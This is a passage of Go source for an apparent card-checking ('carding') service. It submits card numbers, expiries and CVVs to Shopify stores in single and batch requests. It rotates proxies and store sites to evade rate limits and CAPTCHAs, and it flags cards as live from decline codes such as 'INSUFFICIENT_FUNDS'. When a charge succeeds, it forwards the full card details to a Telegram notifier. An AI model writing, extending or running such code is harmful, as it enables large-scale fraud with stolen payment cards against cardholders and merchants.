		Ano: strings.TrimSpace(parts[2]),
		CVV: strings.TrimSpace(parts[3]),
	}, nil
}

var approvedResponses = map[string]bool{
	"INSUFFICIENT_FUNDS": true,
	"INCORRECT_CVC":      true,
}

// loadSites reads the legacy plain URL list (sites.txt). The HTTP layer uses
// loadSitePool() (pool.go) instead, this helper only keeps the old path
// working for tooling that wants the raw URL slice.
// sitesSlice returns the cached sites slice via atomic load - no mutex, no allocation.
func sitesSlice() []string {
	v := sitesAtom.Load()
	if v == nil {
		return nil
	}
	return v.([]string)
}

func jsonResp(w http.ResponseWriter, code int, v interface{}) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	json.NewEncoder(w).Encode(v)
}

// buildResult assembles the JSON-ready map from a CheckResult.
// site is the store the check ran against, proxy the (normalised) proxy URL.
func buildResult(ccRaw string, res CheckResult, elapsed string, site string, proxy string) map[string]string {
	priceStr := res.Price
	if priceStr == "" || priceStr == "0.00" {
		priceStr = "?"
	}
	currStr := res.Currency
	if currStr == "" {
		currStr = "USD"
	}
	gateStr := res.Gateway
	if gateStr == "" {
		gateStr = "Shopify Payments"
	}
	isCharged := "False"
	isApproved := "False"
	// Outcome is driven by the raw Shopify status code (CheckResult.Code) when
	// one is known; the display string is only the fallback signal.
	outcome := classifyOutcome(res)
	if outcome == outcomeCharged {
		isCharged = "True"
	} else if outcome == outcomeApproved {
		// Bank was reached (FailedReceipt, ActionRequiredReceipt, messageUntranslated, etc.)
		// outcome=approved means Python returned True as first value = card is live
		isApproved = "True"
	}
	if approvedResponses[res.Response] {
		isApproved = "True"
	}
	displayResponse := displayResponseFor(res)
	// Human readable message (apiBuildResponse semantics): "Payment
	// Successful" on a charge, the raw response text otherwise.
	message := res.Response
	if outcome == outcomeCharged {
		message = "Payment Successful"
	}
	return map[string]string{
		"Response": displayResponse,
		"Message":  message,
		"Code":     res.Code,
		"Site":     site,
		"Proxy":    apiProxyDisplay(proxy),
		"CC":       ccRaw,
		"Price":    priceStr + " " + currStr,
		"Gate":     gateStr,
		"Charged":  isCharged,
		"Approved": isApproved,
		"Time":     elapsed,
	}
}

// proxyKey identifies a proxy without the rotating password so a credential
// rotation does not create a second cache entry for the same host/user.
func proxyKey(proxyURL string) string {
	// Key the cooldown by the full proxy URL (including password/session).
	// Rotating-credential pools reuse host:user with a fresh password per
	// request; collapsing them to host|user let one dead session poison every
	// live rotation for up to 30 minutes, forcing DIRECT fallback (429/CAPTCHA).
	return strings.TrimSpace(proxyURL)
}

// proxyFaultTTL classifies a proxy error. Only proxy/transport faults may
// poison the proxy: a store-side HTTP 4xx/5xx (429, 422, 401, sold out) is
// the site's answer, not a dead egress.
//
// Cooldown is capped at the older API's short 2-minute window. A long 30-minute
// ban on 402/407 kept healthy rotating proxies out of rotation for too long.
func proxyFaultTTL(err error) time.Duration {
	if err == nil {
		return 0
	}
	s := strings.ToLower(err.Error())
	switch {
	case strings.Contains(s, "402") || strings.Contains(s, "407") ||
		strings.Contains(s, "proxy authentication") || strings.Contains(s, "payment required"):
		return 2 * time.Minute
	case strings.Contains(s, "connection refused") ||
		strings.Contains(s, "no such host") || strings.Contains(s, "proxyconnect") ||
		strings.Contains(s, "proxy_") || strings.Contains(s, "conn_err") ||
		strings.Contains(s, "dial ") || strings.Contains(s, "tls handshake") ||
		strings.Contains(s, "timeout"):
		return 2 * time.Minute
	}
	return 0
}

// markProxyBadIfFault only cools down a proxy for a real egress fault.
//
// A card-budget abort is not an egress fault: the request was cancelled by
// this process, so it must never poison the proxy.
func markProxyBadIfFault(proxyURL string, err error) {
	if err == nil || proxyURL == "" {
		return
	}
	if errors.Is(err, context.Canceled) || errors.Is(err, context.DeadlineExceeded) {
		return
	}
	// A slow-but-alive proxy timing out against a slow store is a per-request
	// deadline, not a dead egress. Poisoning it for minutes forced every later
	// card onto DIRECT (burned Render IP -> 429/401/CAPTCHA). Only definitive
	// proxy/auth/connect faults enter cooldown.
	var te interface{ Timeout() bool }
	if errors.As(err, &te) && te.Timeout() {
		return
	}
	ls := strings.ToLower(err.Error())
	if strings.Contains(ls, "timeout") || strings.Contains(ls, "deadline exceeded") || strings.Contains(ls, "awaiting headers") {
		return
	}
	if d := proxyFaultTTL(err); d > 0 {
		markProxyBadFor(proxyURL, d)
	}
}

// badProxy remembers proxies that failed the PCI vault with a permanent
// proxy error (402 quota / 407 auth / connect failure). The direct route works
// from Heroku, so later cards must not spend the card deadline retrying a proxy
// that is already known to be dead.
var badProxy sync.Map

// proxyBad reports whether the proxy is in its cooldown window.
func proxyBad(proxyURL string) bool {
	if proxyURL == "" {
		return false
	}
	key := proxyKey(proxyURL)
	if key == "" {
		return false
	}
	v, ok := badProxy.Load(key)
	if !ok {
		return false
	}
	if time.Now().Before(v.(time.Time)) {
		return true
	}
	badProxy.Delete(key)
	return false
}

// markProxyBadFor puts a failed proxy into a cooldown.
func markProxyBadFor(proxyURL string, d time.Duration) {
	key := proxyKey(proxyURL)
	if key == "" || d <= 0 {
		return
	}
	badProxy.Store(key, time.Now().Add(d))
}

// isProxyFatalCheck reports a card failure caused by the caller's proxy or
// the vault transport. Retrying another store reuses the same proxy and only
// burns the card deadline, so the caller should stop after the first hit.
func isProxyFatalCheck(res CheckResult) bool {
	if res.Success || res.Response == "ORDER_PLACED" {
		return false
	}
	up := strings.ToUpper(res.Response + " " + res.Code)
	for _, marker := range []string{"VAULT:", "PROXY_", "PROXYCONNECT", "CF_403"} {
		if strings.Contains(up, marker) {
			return true
		}
	}
	return false
}

func handleCheck(w http.ResponseWriter, r *http.Request) {

	// - Concurrency gate: non-blocking acquire -
	// If all maxWorkers slots are busy, return 503 immediately.
	// Bot sees 503 -> record_error() -> routes CC to next node instead of waiting.
	select {
	case workerSem <- struct{}{}:
		defer func() { <-workerSem }()
	case <-time.After(gateWait):
		jsonResp(w, 503, map[string]string{"error": "at capacity", "statusCode": "RATE_LIMITED"})
		return
	case <-r.Context().Done():
		// Client gave up while waiting: free the slot, nothing to write.
		return
	}
	activeWorkers.Add(1)
	defer activeWorkers.Add(-1)

	// Count the request and track the in-flight work.
	statTotal.Add(1)
	statInFlight.Add(1)
	defer statInFlight.Add(-1)

	// - Request parameters -
	// cc (CC|MM|YY|CVV), site (pinned store), proxy, under (price ceiling).
	params, err := apiParseParams(r)
	if err != nil {
		if errors.Is(err, apiErrInvalidUnder) {
			jsonResp(w, 400, map[string]string{"error": "Invalid under= value"})
			return
		}
		jsonResp(w, 400, map[string]string{"error": "Missing CC. Use: /?CC|MM|YY|CVV&proxy=host:port:user:pass"})
		return
	}
	ccRaw := params.CC

	proxyNorm, err := apiNormalizeProxy(params.Proxy)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "Invalid proxy: " + err.Error()})
		return
	}
	if proxyNorm == "" && !cfg.AllowDirect {
		jsonResp(w, 400, map[string]string{"error": errDirectDisabled.Error()})
		return
	}

	parsed, err := parseCCString(ccRaw)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": err.Error()})
		return
	}

	// - Pinned site: the caller asked for this exact store -
	// A pinned site is used as-is: it is never auto-replaced and never
	// evicted (the caller owns it).
	pinnedSite := ""
	if raw := strings.TrimSpace(params.Site); raw != "" {
		pinnedSite = siteNormalizeURL(raw)
		if !poolHasSite(pinnedSite) {
			log.Printf("[api] pinned site=%s is not in the pool - using it anyway", pinnedSite)
		}
	}

	// Nothing to check against (empty pool or no site under the price
	// ceiling) -> 503, the bot routes the card to another node.
	if pinnedSite == "" && pickSiteFromPool(siteInfos(), nil, params.MaxPrice, params.HasMaxPrice) == "" {
		jsonResp(w, 503, map[string]string{"error": "No sites loaded"})
		return
	}

	// - Overall card deadline: 50s -
	// Bot VPS timeout = 75s. We abort at 50s so Go returns a clean 504 response
	// well before the bot-side timeout fires. Prevents zombie goroutines from
	// holding workers past the point the bot has already given up.
	//
	// The deadline is a real context, not just a select() timeout: it is
	// handed to processCard and from there to every stage and every outbound
	// request. When it fires the worker goroutine unwinds immediately instead
	// of running on behind a response that was already written (the
	// 2,623-vs-300 goroutine pile-up).
	ctx, cancel := context.WithTimeout(r.Context(), cardDeadline)
	defer cancel()

	type cardResult struct {
		res  CheckResult
		site string
	}
	done := make(chan cardResult, 1)
	go func() {
		t := time.Now()
		_ = t
		var res CheckResult
		// tried holds every site already used by this request so a
		// later attempt never lands back on a dead site.
		tried := make(map[string]bool)
		usedSite := pinnedSite // "" when auto-picking
		started := time.Now()
		for attempt := 0; attempt <= maxRetries; attempt++ {
			// No new site attempt on a spent budget: the handler already
			// answered CARD_DECLINED for this card.
			if ctx.Err() != nil {
				if res.Response == "" {
					res = opsAbortResult(ctx, "Shopify Payments", "0.00", "USD")
				}
				break
			}
			// Leave room to wrap up before the 25s handler deadline: never
			// start another full attempt when the budget is already spent.
			if attempt > 0 && time.Since(started) > 18*time.Second {
				log.Printf("[retry] card budget spent - returning last result reason=%q code=%q", res.Response, res.Code)
				break
			}
			site := usedSite
			if attempt > 0 && pinnedSite == "" {
				// force a fresh pick on the next attempt
				site = ""
			}
			if site == "" {
				site = pickSiteFromPool(siteInfos(), tried, params.MaxPrice, params.HasMaxPrice)
				if site == "" {
					// pool exhausted: break with the last result
					break
				}
			}
			usedSite = site
			tried[site] = true
			res = processCard(ctx, parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, site, proxyNorm)
			rotateOnBlock(res)
			// deterministic dead end: drop the site instead of retrying it forever
			if pinnedSite == "" && res.Code != "" && isCodeEvictable(res.Code) {
				log.Printf("[evict] site=%s code=%s - dropping site", site, res.Code)
				evictSite(site, "")
				denyListSite(site)
			}
			if isProxyFatalCheck(res) {
				log.Printf("[retry] proxy/vault failure - not retrying another site: %q", res.Response)
				break
			}
			if !isRetryableCheck(res) {
				break
			}
			log.Printf("[retry] attempt=%d site=%s reason=%q code=%q", attempt, site, res.Response, res.Code)
		}
		if res.Response == "" {
			// the pool was exhausted before any attempt ran
			res.Response = "NO SITES"
		}
		// - Statistics: per site and global -
		outcome := classifyOutcome(res)
		switch outcome {
		case outcomeCharged:
			recordSiteResult(usedSite, "charged")
			statRecord("charged")
		case outcomeApproved:
			recordSiteResult(usedSite, "approved")
			statRecord("approved")
		case outcomeDeclined:
			recordSiteResult(usedSite, "declined")
			statRecord("declined")
		default:
			recordSiteResult(usedSite, "error")
			statRecord("error")
		}
		done <- cardResult{res, usedSite}
	}()

	t0 := time.Now()
	select {
	case cr := <-done:
		elapsed := fmt.Sprintf("%.1fs", time.Since(t0).Seconds())
		result := buildResult(ccRaw, cr.res, elapsed, cr.site, proxyNorm)
		if result["Charged"] == "True" {
			bin := binLookup(parsed.CC[:6])
			tgNotifyCharged(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, result["Gate"], cr.res.Price, cr.res.Currency, cr.site, bin)
		}
		jsonResp(w, 200, result)
	case <-time.After(cardDeadline):
		// Cancel the card first: the goroutine releases its socket, its
		// back-off timer and the vault slot, then exits. Only the buffered
		// `done` channel keeps it from blocking on a write nobody reads.
		cancel()
		// API contract: no engine/transport errors in the caller-facing
		// response. A card that could not finish is reported as a decline;
		// Message keeps the internal reason for logs/debug.
		jsonResp(w, 200, map[string]string{"Response": "CARD_DECLINED", "Message": "timeout", "Code": "", "Gate": "", "Charged": "False", "Approved": "False"})
	}
}

// handleBatch: POST body = one CC per line (plain text, up to 64 MB).
// Streams NDJSON results back as each card finishes.
// ?proxy=host:port:user:pass&site=host&under=5
func handleBatch(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		jsonResp(w, 405, map[string]string{"error": "POST only"})
		return
	}
	// Track the in-flight batch (statTotal is counted per card below).

	// - Query parameters (the body holds the cards, never the params) -
	q := r.URL.Query()
	proxyNorm, err := apiNormalizeProxy(q.Get("proxy"))
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "Invalid proxy: " + err.Error()})
		return
	}
	if proxyNorm == "" && !cfg.AllowDirect {
		jsonResp(w, 400, map[string]string{"error": errDirectDisabled.Error()})
		return
	}
	maxPrice, hasMaxPrice := 0.0, false
	if under := strings.TrimSpace(q.Get("under")); under != "" {
		f, ferr := strconv.ParseFloat(under, 64)
		if ferr != nil {
			jsonResp(w, 400, map[string]string{"error": "Invalid under= value"})
			return
		}
		maxPrice, hasMaxPrice = f, true
	}
	// Pinned site: the caller asked for this exact store.
	pinnedSite := ""
	if raw := strings.TrimSpace(q.Get("site")); raw != "" {
		pinnedSite = siteNormalizeURL(raw)
		if !poolHasSite(pinnedSite) {
			log.Printf("[api] pinned site=%s is not in the pool - using it anyway", pinnedSite)
		}
	}

	r.Body = http.MaxBytesReader(w, r.Body, 64<<20)
	body, err := io.ReadAll(r.Body)
	if err != nil {
		jsonResp(w, 400, map[string]string{"error": "body read: " + err.Error()})
		return
	}
	var ccs []string
	for _, l := range strings.Split(string(body), "\n") {
		l = strings.TrimSpace(l)
		if l != "" && !strings.HasPrefix(l, "#") {
			ccs = append(ccs, l)
		}
	}
	if len(ccs) == 0 {
		jsonResp(w, 400, map[string]string{"error": "No valid CCs in body"})
		return
	}

	w.Header().Set("Content-Type", "application/x-ndjson")
	w.Header().Set("X-Accel-Buffering", "no")
	w.WriteHeader(200)
	flusher, canFlush := w.(http.Flusher)

	// Cap goroutines per batch to avoid FD exhaustion.
	// Each card holds ~10 file descriptors; the cap is batchWorkers
	// (200 by default, overridable with BATCH_WORKERS) -> ~2000 FDs per
	// batch, safe under 65535.
	concurrency := batchWorkers
	if concurrency > len(ccs) {
		concurrency = len(ccs)
	}
	pool := make(chan struct{}, concurrency)

	// results streams back to the writer as cards finish (NDJSON, arrival order)
	results := make(chan []byte, len(ccs))
	var wg sync.WaitGroup
	for _, ccRaw := range ccs {
		wg.Add(1)
		go func(ccLine string) {
			defer wg.Done()
			// Acquire batch pool slot - blocks until a slot is free
			pool <- struct{}{}
			defer func() { <-pool }()

			// Per-card budget: the batch itself is unbounded, so every card
			// gets its own cardDeadline context. It is bound to the request
			// context too, so a client that disconnects stops the whole batch
			// instead of leaving its cards running.
			ctx, cancel := context.WithTimeout(r.Context(), cardDeadline)
			defer cancel()

			// Count this card and track it as in-flight.
			statTotal.Add(1)
			statInFlight.Add(1)
			defer statInFlight.Add(-1)

			parsed, err := parseCCString(ccLine)
			if err != nil {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": err.Error()})
				results <- b
				return
			}
			if pinnedSite == "" && pickSiteFromPool(siteInfos(), nil, maxPrice, hasMaxPrice) == "" {
				b, _ := json.Marshal(map[string]string{"CC": ccLine, "error": "No sites"})
				results <- b
				return
			}

			t0 := time.Now()
			// Every card gets its own exclusion set.
			tried := make(map[string]bool)
			usedSiteBatch := pinnedSite // "" when auto-picking
			var res CheckResult
			started := time.Now()
			for attempt := 0; attempt <= maxRetries; attempt++ {
				// The card budget ended: stop instead of starting another site.
				if ctx.Err() != nil {
					if res.Response == "" {
						res = opsAbortResult(ctx, "Shopify Payments", "0.00", "USD")
					}
					break
				}
				if attempt > 0 && time.Since(started) > 18*time.Second {
					log.Printf("[retry] card budget spent - returning last result reason=%q code=%q", res.Response, res.Code)
					break
				}
				site := usedSiteBatch
				if attempt > 0 && pinnedSite == "" {
					// force a fresh pick on the next attempt
					site = ""
				}
				if site == "" {
					site = pickSiteFromPool(siteInfos(), tried, maxPrice, hasMaxPrice)
					if site == "" {
						// pool exhausted: keep the last result
						break
					}
				}
				usedSiteBatch = site
				tried[site] = true
				res = processCard(ctx, parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, site, proxyNorm)
				rotateOnBlock(res)
				// deterministic dead end: drop the site instead of retrying it forever
				if pinnedSite == "" && res.Code != "" && isCodeEvictable(res.Code) {
					log.Printf("[evict] site=%s code=%s - dropping site", site, res.Code)
					evictSite(site, "")
					denyListSite(site)
				}
				if isProxyFatalCheck(res) {
					log.Printf("[retry] proxy/vault failure - not retrying another site: %q", res.Response)
					break
				}
				if !isRetryableCheck(res) {
					break
				}
				log.Printf("[retry] attempt=%d site=%s reason=%q code=%q", attempt, site, res.Response, res.Code)
			}
			if res.Response == "" {
				// the pool was exhausted before any attempt ran
				res.Response = "NO SITES"
			}
			// - Statistics: per site and global -
			outcome := classifyOutcome(res)
			switch outcome {
			case outcomeCharged:
				recordSiteResult(usedSiteBatch, "charged")
				statRecord("charged")
			case outcomeApproved:
				recordSiteResult(usedSiteBatch, "approved")
				statRecord("approved")
			case outcomeDeclined:
				recordSiteResult(usedSiteBatch, "declined")
				statRecord("declined")
			default:
				recordSiteResult(usedSiteBatch, "error")
				statRecord("error")
			}
			elapsed := fmt.Sprintf("%.1fs", time.Since(t0).Seconds())
			out := buildResult(ccLine, res, elapsed, usedSiteBatch, proxyNorm)
			if out["Charged"] == "True" {
				bin := binLookup(parsed.CC[:6])
				tgNotifyCharged(parsed.CC, parsed.Mes, parsed.Ano, parsed.CVV, out["Gate"], res.Price, res.Currency, usedSiteBatch, bin)
			}
			b, _ := json.Marshal(out)
			results <- b
		}(ccRaw)
	}
	go func() { wg.Wait(); close(results) }()
	for line := range results {
		w.Write(line)
		w.Write([]byte("\n"))
		if canFlush {
			flusher.Flush()
		}
	}
}

// handleHealth returns live stats.
func handleHealth(w http.ResponseWriter, r *http.Request) {
	sc := len(sitesSlice())
	jsonResp(w, 200, opsHealthPayload(map[string]interface{}{
		"status":       "ok",
		"sites":        sc,
		"workers_cap":  maxWorkers,
		"workers_busy": int(activeWorkers.Load()),
	}))
}

// handleStats returns system-level VPS stats for the /apivps command.
func handleStats(w http.ResponseWriter, r *http.Request) {
	sc := len(sitesSlice())

	// - uptime -
	uptimeSec := int64(time.Since(apiStartTime).Seconds())

	// - CPU cores -
	cores := runtime.NumCPU()

	// - load average (/proc/loadavg) -
	var load1, load5, load15 float64
	if raw, err := os.ReadFile("/proc/loadavg"); err == nil {
		fmt.Sscanf(string(raw), "%f %f %f", &load1, &load5, &load15)
	}
	cpuPct := 0.0
	if cores > 0 {
		cpuPct = load1 / float64(cores) * 100
		if cpuPct > 100 {
			cpuPct = 100
		}
	}

	// - RAM (/proc/meminfo) -
	var ramTotalKB, ramFreeKB, ramAvailKB int64
	if raw, err := os.ReadFile("/proc/meminfo"); err == nil {
		for _, line := range strings.SplitN(string(raw), "\n", 30) {
			var key string
			var val int64
			fmt.Sscanf(line, "%s %d", &key, &val)
			switch key {
			case "MemTotal:":
				ramTotalKB = val
			case "MemFree:":
				ramFreeKB = val
			case "MemAvailable:":
				ramAvailKB = val
			}
		}
	}
	ramUsedKB := ramTotalKB - ramAvailKB
	if ramAvailKB == 0 {
		ramUsedKB = ramTotalKB - ramFreeKB
	}
	// Without /proc/meminfo (Windows/macOS) the ratio would be NaN and the
	// whole JSON body would fail to encode.
	ramPct := 0.0
	if ramTotalKB > 0 {
		ramPct = math.Round(float64(ramUsedKB)/float64(ramTotalKB)*1000) / 10
	}

	var diskUsedGB, diskTotalGB float64

	jsonResp(w, 200, opsStatsPayload(map[string]interface{}{
		"cpu_pct":       math.Round(cpuPct*10) / 10,
		"cpu_cores":     cores,
		"ram_used_gb":   math.Round(float64(ramUsedKB)/1e6*100) / 100,
		"ram_total_gb":  math.Round(float64(ramTotalKB)/1e6*100) / 100,
		"ram_pct":       ramPct,
		"disk_used_gb":  math.Round(diskUsedGB*100) / 100,
		"disk_total_gb": math.Round(diskTotalGB*100) / 100,
		"load_1m":       math.Round(load1*100) / 100,
		"load_5m":       math.Round(load5*100) / 100,
		"load_15m":      math.Round(load15*100) / 100,
		"uptime_sec":    uptimeSec,
		"active_checks": int(activeWorkers.Load()),
		"workers_cap":   maxWorkers,
		"sites":         sc,
		"goroutines":    runtime.NumGoroutine(),
	}))
}

func main() {
	// - Raise file descriptor limit (Linux only, no-op on other OS) -
	raiseNofileLimit()

	// - Use all CPU cores -
	runtime.GOMAXPROCS(runtime.NumCPU())

	rand.Seed(time.Now().UnixNano())

	// Load the site pool (sites.json preferred, sites.txt fallback) and
	// apply the persistent deny-list.
	pool := loadSitePool()
	storeSitePool(pool)
	// keep the legacy slice in sync so /health and /stats keep working
	legacy := make([]string, 0, len(pool))
	for u := range pool {
		legacy = append(legacy, u)
	}
	sitesAtom.Store(legacy)
	log.Printf("[api] loaded %d sites into memory cache (deny-list applied)", len(legacy))

	port := os.Getenv("PORT")
	if port == "" {
		port = "8081"
	}

	mux := http.NewServeMux()
	mux.HandleFunc("/", handleCheck)
	mux.HandleFunc("/batch", handleBatch)
	mux.HandleFunc("/health", handleHealth)
	mux.HandleFunc("/stats", handleStats)
	// Aliases of the Python reference (shp.py).
	mux.HandleFunc("/shopify/v1/check", handleCheck)
	mux.HandleFunc("/api/stats", handleStats)
	// Failure traces of the last checks: /debug lists them, /debug/{id}
	// serves one trace.
	mux.HandleFunc("/debug", apiHandleDebugList)
	mux.HandleFunc("/debug/", apiHandleDebugDetail)
	mux.HandleFunc("/debug/device", handleDebugDevice)

	srv := &http.Server{
		Addr:    "0.0.0.0:" + port,
		Handler: mux,
		// ReadHeaderTimeout: short - headers should arrive fast.
		ReadHeaderTimeout: 10 * time.Second,
		// ReadTimeout: body read for batch POST (up to 64 MB); must be generous.
		ReadTimeout: 60 * time.Second,
		// WriteTimeout: a 50-card batch - 30s/card = 1500s worst case.
		// Set 0 (unlimited) - the batch handler manages its own timeouts internally.
		WriteTimeout: 0,
		// IdleTimeout: keep connections alive for bot reuse.
		IdleTimeout:    120 * time.Second,
		MaxHeaderBytes: 1 << 20,
	}

	log.Printf("[api] listening on :%s | workers=%d batch_concurrency=%d pci_sem=%d cpus=%d sites=%d evicted=%d go=%s",
		port, maxWorkers, batchWorkers, cap(pciSemaphore), runtime.NumCPU(),
		len(legacy), len(deniedSites()), runtime.Version())

	// - Graceful shutdown -
	// A signal (Ctrl-C / SIGTERM) stops the listener and gives the
	// in-flight requests 30 s to finish before the process exits.
	srvErr := make(chan error, 1)
	go func() {
		srvErr <- srv.ListenAndServe()
	}()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, os.Interrupt, syscall.SIGTERM)

	select {
	case err := <-srvErr:
		if err != nil && err != http.ErrServerClosed {
			log.Fatal(err)
		}
	case sig := <-sigCh:
		log.Printf("[api] %s received - draining (busy workers: %d)", sig, activeWorkers.Load())
		ctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		if err := srv.Shutdown(ctx); err != nil {
			log.Printf("[api] shutdown error: %v", err)
		}
		log.Printf("[api] shutdown complete (busy workers at exit: %d)", activeWorkers.Load())
	}
}
